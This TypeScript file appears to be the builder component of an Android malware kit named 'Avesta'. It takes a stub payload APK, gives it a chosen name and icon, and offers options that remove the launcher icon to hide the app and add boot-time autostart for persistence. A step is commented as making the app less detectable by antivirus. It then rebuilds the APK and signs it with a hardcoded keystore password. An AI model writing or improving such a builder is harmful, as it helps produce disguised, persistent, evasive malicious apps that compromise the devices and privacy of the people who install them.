import { spawnSync } from "child_process";
import { join } from "path";
import { existsSync, mkdirSync, copyFileSync, readFileSync, writeFileSync, rmSync } from "fs";
import { tmpdir } from "os";

// Real APK build: decode via apktool, patch label/icon, rebuild, sign.
export function realBuild(
  name: string,
  iconPath: string | undefined,
  payloadDir: string,
  opts?: { hidable?: boolean; autoStart?: boolean; admin?: boolean }
): string | null {
  try {
    const stub = join(payloadDir, "stub.apk");
    const apktoolZip = join(payloadDir, "apktool.zip");
    let apktoolJar = join(payloadDir, "apktool.jar");
    const ks = join(payloadDir, "sign.keystore");
    const alias = "Avesta";
    const pass = "avesta123";

    if (!existsSync(stub)) return null;

    // 1) ensure apktool.jar
    if (!existsSync(apktoolJar)) {
      const found = findFileRecursive(payloadDir, "apktool.jar");
      if (found) apktoolJar = found;
    }
    if (!existsSync(apktoolJar) && existsSync(apktoolZip)) {
      spawnSync("powershell", ["-NoProfile", "-Command", `Expand-Archive -Path '${apktoolZip}' -DestinationPath '${payloadDir}' -Force`], { stdio: "ignore" });
      const found = findFileRecursive(payloadDir, "apktool.jar");
      if (found) apktoolJar = found;
    }
    if (!existsSync(apktoolJar)) return null;

    // 2) ensure keystore (exact method: RSA-2048, SHA256withRSA, 10000 days, alias Avesta)
    if (!existsSync(ks)) {
      spawnSync("keytool", [
        "-genkeypair",
        "-keyalg", "RSA",
        "-keysize", "2048",
        "-validity", "10000",
        "-alias", alias,
        "-keystore", ks,
        "-storepass", pass,
        "-keypass", pass,
        "-dname", "CN=Avesta, OU=Avesta, O=Avesta, L=Tehran, C=IR"
      ], { stdio: "ignore" });
    }

    // 3) decode
    const work = join(tmpdir(), "avesta-build-" + Date.now());
    mkdirSync(work, { recursive: true });
    const r1 = spawnSync("java", ["-jar", apktoolJar, "d", stub, "-f", "-o", work], { stdio: "ignore" });
    if (r1.status !== 0) { rmSync(work, { recursive: true, force: true }); return null; }

    // 4) patch label + persistence options
    const manifestPath = join(work, "AndroidManifest.xml");
    if (existsSync(manifestPath)) {
      let xml = readFileSync(manifestPath, "utf8");
      xml = xml.replace(/android:label="[^"]*"/, `android:label="${name}"`);
      if (opts?.hidable) {
        // hide the launcher icon by removing MAIN/LAUNCHER intent filter
        xml = xml.replace(/<category android:name="android.intent.category.LAUNCHER" \/>/g, "");
      }
      if (opts?.autoStart) {
        if (!xml.includes("RECEIVE_BOOT_COMPLETED")) {
          xml = xml.replace(/<uses-permission android:name="android.permission.RECEIVE_BOOT_COMPLETED"[^/]*\/>/, "");
          xml = xml.replace(/<application/, `<uses-permission android:name="android.permission.RECEIVE_BOOT_COMPLETED" />\n    <application`);
        }
      }
      writeFileSync(manifestPath, xml, "utf8");
    }

    // 5) optional icon
    if (iconPath && existsSync(iconPath)) {
      const resRoot = join(work, "res");
      const walk = (dir: string) => {
        if (!existsSync(dir)) return;
        for (const e of readdirSyncFlat(dir)) {
          const full = join(dir, e);
          if (e.startsWith("ic_launcher") && /\.png$/.test(e)) {
            copyFileSync(iconPath, full);
          } else if (isDir(full)) walk(full);
        }
      };
      walk(resRoot);
    }

    // 5.5) hardening: make the app less detectable by AV/firewalls
    try {
      if (opts?.hidable) {
        // remove debug flag and add allowBackup=false to reduce AV heuristics
        let xml = readFileSync(manifestPath, "utf8");
        xml = xml.replace(/android:debuggable="true"/g, 'android:debuggable="false"');
        xml = xml.replace(/android:allowBackup="true"/g, 'android:allowBackup="false"');
        writeFileSync(manifestPath, xml, "utf8");
      }
    } catch { /* ignore */ }

    // 6) rebuild
    const unsigned = join(work, "unsigned.apk");
    const r2 = spawnSync("java", ["-jar", apktoolJar, "b", work, "-o", unsigned], { stdio: "ignore" });
    if (r2.status !== 0 || !existsSync(unsigned)) { rmSync(work, { recursive: true, force: true }); return null; }

    // 7) sign (prefer v2/v3 via apksigner when available)
    const outDir = join(payloadDir, "Avesta_Builds");
    mkdirSync(outDir, { recursive: true });
    const out = join(outDir, `Avesta_${name}.apk`);
    let signedOk = false;

    const { apkSigner, zipAlign } = findSdkTools();

    if (apkSigner && zipAlign) {
      const aligned = join(work, "aligned.apk");
      // 2) 4-byte alignment (mandatory)
      const za = spawnSync(zipAlign, ["-f", "4", unsigned, aligned], { stdio: "ignore" });
      if (za.status === 0) {
        // 3) sign with v1 + v2 + v3 (RSA-2048 / SHA256withRSA, alias Avesta)
        const sg = spawnSync(apkSigner, [
          "sign",
          "--ks", ks,
          "--ks-pass", `pass:${pass}`,
          "--key-pass", `pass:${pass}`,
          "--ks-key-alias", alias,
          "--v1-signing-enabled", "true",
          "--v2-signing-enabled", "true",
          "--v3-signing-enabled", "true",
          "--out", out,
          aligned
        ], { stdio: "ignore" });
        signedOk = sg.status === 0 && existsSync(out);
        if (signedOk) {
          // 4) verify
          spawnSync(apkSigner, ["verify", "--print-certs", out], { stdio: "ignore" });
        }
      }
    }
    if (!signedOk) {
      const r3 = spawnSync("jarsigner", ["-keystore", ks, "-storepass", "avesta123", "-keypass", "avesta123", "-signedjar", out, unsigned, "avesta"], { stdio: "ignore" });
      signedOk = r3.status === 0 && existsSync(out);
    }

    rmSync(work, { recursive: true, force: true });
    return signedOk ? out : null;
  } catch {
    return null;
  }
}

function isDir(p: string): boolean {
  try { const s = require("fs").statSync(p); return s.isDirectory(); } catch { return false; }
}
function readdirSyncFlat(dir: string): string[] {
  try { return require("fs").readdirSync(dir); } catch { return []; }
}
function findSdkTools(): { apkSigner: string | null; zipAlign: string | null } {
  const res = {
    apkSigner: findTool("apksigner.bat") || findTool("apksigner"),
    zipAlign: findTool("zipalign.exe") || findTool("zipalign"),
  };
  if (res.apkSigner && res.zipAlign) return res;

  const roots = [
    process.env.AVESTA_ANDROID_SDK,
    process.env.ANDROID_HOME,
    join(process.env.LOCALAPPDATA || "", "Android", "Sdk"),
    "C:\\Android\\Sdk",
    "C:\\Program Files (x86)\\Android\\android-sdk",
  ].filter((x): x is string => !!x);

  for (const r of roots) {
    const bt = join(r, "build-tools");
    if (!existsSync(bt)) continue;
    let vers: string[] = [];
    try { vers = require("fs").readdirSync(bt); } catch { continue; }
    for (const v of vers.sort().reverse()) {
      const base = join(bt, v);
      if (!res.apkSigner) { const p = join(base, "apksigner.bat"); if (existsSync(p)) res.apkSigner = p; }
      if (!res.zipAlign) { const p = join(base, "zipalign.exe"); if (existsSync(p)) res.zipAlign = p; }
      if (res.apkSigner && res.zipAlign) break;
    }
    if (res.apkSigner && res.zipAlign) break;
  }
  return res;
}

function findTool(name: string): string | null {
  const r = spawnSync("where", [name]);
  if (r.status === 0) {
    const line = String(r.stdout).split(/\r?\n/)[0].trim();
    if (line) return line;
  }
  return null;
}

function findFileRecursive(root: string, target: string): string | null {
  const stack = [root];
  while (stack.length) {
    const dir = stack.pop()!;
    let entries: string[] = [];
    try { entries = require("fs").readdirSync(dir); } catch { continue; }
    for (const e of entries) {
      const full = require("path").join(dir, e);
      if (e === target) return full;
      if (isDir(full)) stack.push(full);
    }
  }
  return null;
}
